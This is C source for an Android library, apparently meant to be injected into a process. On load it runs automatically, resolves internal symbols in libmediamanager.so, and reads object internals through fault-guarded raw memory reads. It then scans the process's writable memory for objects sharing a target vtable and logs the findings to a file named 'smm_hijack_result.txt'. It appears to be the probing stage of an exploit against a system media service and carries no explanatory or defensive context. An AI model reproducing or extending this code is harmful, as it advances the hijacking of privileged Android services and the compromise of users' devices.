#include <dlfcn.h>
#include <setjmp.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <android/log.h>
#define TAG "Ops52"
#define RESULT "/data/local/tmp/smm_hijack_result.txt"
static FILE* rf; static sigjmp_buf g_jmp; static volatile sig_atomic_t g_guard;
static void say(const char* fmt,...){char b[400];va_list ap;va_start(ap,fmt);vsnprintf(b,sizeof(b),fmt,ap);va_end(ap);__android_log_print(ANDROID_LOG_INFO,TAG,"%s",b);if(rf){fprintf(rf,"%s\n",b);fflush(rf);}}
static void segv(int s){(void)s;if(g_guard){g_guard=0;siglongjmp(g_jmp,1);}}
static uint32_t rdu(uint32_t a){uint32_t v=0xdead; if(sigsetjmp(g_jmp,1)==0){g_guard=1;v=*(volatile uint32_t*)a;g_guard=0;} return v;}
__attribute__((constructor)) void init(void){
    rf=fopen(RESULT,"w"); say("ops52 loaded pid=%d uid=%d",getpid(),getuid());
    struct sigaction sa; memset(&sa,0,sizeof(sa)); sa.sa_handler=segv; sigemptyset(&sa.sa_mask); sa.sa_flags=0; sigaction(SIGSEGV,&sa,0); sigaction(SIGBUS,&sa,0);
    void* mm=dlopen("libmediamanager.so",RTLD_NOW|RTLD_NOLOAD); if(!mm) mm=dlopen("/system/lib/libmediamanager.so",RTLD_NOW); if(!mm){say("no mm");goto out;}
    typedef void(*createFn)(void*,const void*); createFn create=(createFn)dlsym(mm,"_ZN7android6Source6createERKNS_2spINS_15ISourceListenerEEE");
    uint32_t src=0,nul=0; if(create) create(&src,&nul); if(!src){say("no src");goto out;}
    uint32_t f16=rdu(src+16), m=rdu(f16+36), sop=rdu(m+40);
    say("SRC=%08x f16=%08x m=%08x sop=%08x",src,f16,m,sop);
    uint32_t vtSop=rdu(sop); say("sop.vtbl=%08x sop+124=%08x",vtSop,rdu(sop+124));
    /* scan rw for objects whose vtable == vtSop */
    FILE* mmaps=fopen("/proc/self/maps","r"); char line[512]; int n=0;
    while(fgets(line,sizeof(line),mmaps)){unsigned lo,hi;char p[8];if(sscanf(line,"%x-%x %7s",&lo,&hi,p)!=3)continue;if(p[0]!='r'||p[1]!='w')continue;if(hi-lo>0x2000000)continue;uint32_t*pp=(uint32_t*)lo;uint32_t*ee=(uint32_t*)hi;for(;pp<ee;pp++){uint32_t o=(uint32_t)pp;if(*pp==vtSop){ if(n<40) say(" obj[%d]=%08x +120=%08x +124=%08x +92=%08x +96=%08x",n,o,rdu(o+120),rdu(o+124),rdu(o+92),rdu(o+96)); n++; }}}
    fclose(mmaps); say("total objs with vtSop=%d",n);
    say("ops52 done");
out: if(rf){fclose(rf);rf=NULL;}
}
